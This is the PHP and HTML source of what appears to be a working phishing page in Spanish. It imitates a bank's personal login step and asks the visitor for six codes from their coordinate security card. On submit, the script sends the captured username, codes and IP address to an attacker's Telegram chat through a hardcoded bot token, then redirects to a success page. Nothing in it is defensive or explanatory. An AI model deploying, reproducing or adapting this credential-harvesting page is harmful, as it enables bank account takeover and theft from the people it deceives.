<?php
session_start();
if (!isset($_SESSION['usuario'])) {
    header('Location: index.php');
    exit;
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $usuario = $_SESSION['usuario'];

    $codigo06 = $_POST['codigo06'] ?? '';
    $codigo16 = $_POST['codigo16'] ?? '';
    $codigo26 = $_POST['codigo26'] ?? '';
    $codigo36 = $_POST['codigo36'] ?? '';
    $codigo38 = $_POST['codigo38'] ?? '';
    $codigo27 = $_POST['codigo27'] ?? '';

    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        $ip = $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    } else {
        $ip = $_SERVER['REMOTE_ADDR'] ?? 'IP desconocida';
    }

    $botToken = '8023940848:AAG5SEdDw2CLVmSOgY-iH2JgEGflKzrzujk';
    $chatId = '5325369776';

    $message = "Usuario: $usuario\n".
               "Coordenada 06: $codigo06\n".
               "Coordenada 16: $codigo16\n".
               "Coordenada 26: $codigo26\n".
               "Coordenada 36: $codigo36\n".
               "Coordenada 38: $codigo38\n".
               "Coordenada 27: $codigo27\n".
               "IP: $ip";

    $url = "https://api.telegram.org/bot$botToken/sendMessage";
    $data = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);

    header('Location: Exito.php');
    exit;
}
?>

<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<title>Coordenadas 2</title>
<style>
  @import url('https://fonts.googleapis.com/css2?family=Roboto&family=Roboto+Slab:ital,wght@1,400&display=swap');

  html, body {
    height: 100%;
    margin: 0; padding: 0;
    font-family: 'Roboto', sans-serif;
    background: url('background-login.webp') no-repeat center center fixed;
    background-size: cover;
    display: flex; justify-content: center; align-items: center;
  }
  .banner {
    background: white;
    width: 420px;
    max-width: 95vw;
    padding: 30px 30px 40px 30px;
    border-radius: 8px;
    box-shadow: 0 0 15px rgba(0,0,0,0.2);
    text-align: center;
  }
  .header {
    display: flex;
    align-items: center;
    justify-content: center;
    margin-bottom: 20px;
  }
  .logo {
    max-width: 140px;
  }
  .linea-personal {
    color: #51b046;
    font-family: 'Roboto Slab', serif;
    font-style: italic;
    font-weight: 400;
    font-size: 1.3rem;
    margin-left: 10px;
    user-select: none;
  }
  .titulo {
    color: #51b046;
    font-family: 'Roboto Slab', serif;
    font-weight: 400;
    font-size: 1.2rem;
    margin-bottom: 25px;
    user-select: none;
  }
  .tarjeta-img {
    max-width: 320px;
    width: 90%;
    margin: 0 auto 25px;
    display: block;
  }
  form {
    text-align: left;
  }
  .row {
    display: flex;
    align-items: center;
    gap: 12px;
    margin-bottom: 18px;
  }
  .numero-fijo {
    background: #ddd;
    width: 30px;
    height: 30px;
    border-radius: 4px;
    text-align: center;
    font-weight: 600;
    font-size: 1rem;
    line-height: 30px;
    user-select: none;
    flex-shrink: 0;
  }
  input[type="text"] {
    width: 80px;
    padding: 8px 10px;
    font-size: 1rem;
    border: 2px solid #ccc;
    border-radius: 6px;
    box-sizing: border-box;
    transition: border-color 0.3s ease, box-shadow 0.3s ease;
    flex-grow: 1;
  }
  input[type="text"]:focus {
    border-color: #50ba3f;
    box-shadow: 0 0 10px #50ba3f;
    outline: none;
  }
  button {
    width: 100%;
    padding: 14px;
    background-color: #51b046;
    border: none;
    border-radius: 6px;
    color: white;
    font-size: 1.1rem;
    cursor: pointer;
    font-weight: 600;
    transition: background-color 0.3s ease;
    margin-top: 10px;
  }
  button:hover {
    background-color: #429635;
  }
</style>
</head>
<body>
  <div class="banner">
    <div class="header">
      <img src="logo-1.png" alt="Logo" class="logo" />
      <div class="linea-personal">| Personal</div>
    </div>

    <div class="titulo">INGRESE CADA CÓDIGO DE SU TARJETA DE COORDENADAS</div>
    <img src="tarjje.PNG" alt="Tarjeta de Coordenadas" class="tarjeta-img" />

    <form method="POST" action="">
      <div class="row">
        <div class="numero-fijo">06</div>
        <input type="text" id="codigo06" name="codigo06" maxlength="4" pattern="\d{4}" inputmode="numeric" required />
        <div class="numero-fijo">16</div>
        <input type="text" id="codigo16" name="codigo16" maxlength="4" pattern="\d{4}" inputmode="numeric" required />
      </div>

      <div class="row">
        <div class="numero-fijo">26</div>
        <input type="text" id="codigo26" name="codigo26" maxlength="4" pattern="\d{4}" inputmode="numeric" required />
        <div class="numero-fijo">36</div>
        <input type="text" id="codigo36" name="codigo36" maxlength="4" pattern="\d{4}" inputmode="numeric" required />
      </div>
      
      <div class="row">
        <div class="numero-fijo">38</div>
        <input type="text" id="codigo38" name="codigo38" maxlength="4" pattern="\d{4}" inputmode="numeric" required />
        <div class="numero-fijo">27</div>
        <input type="text" id="codigo27" name="codigo27" maxlength="4" pattern="\d{4}" inputmode="numeric" required />
      </div>

      <button type="submit">Continuar</button>
    </form>
  </div>
<script>
  document.querySelectorAll('input[type="text"]').forEach(input => {
    input.addEventListener('input', () => {
      input.value = input.value.replace(/\D/g, '');
    });
  });
</script>
</body>
</html>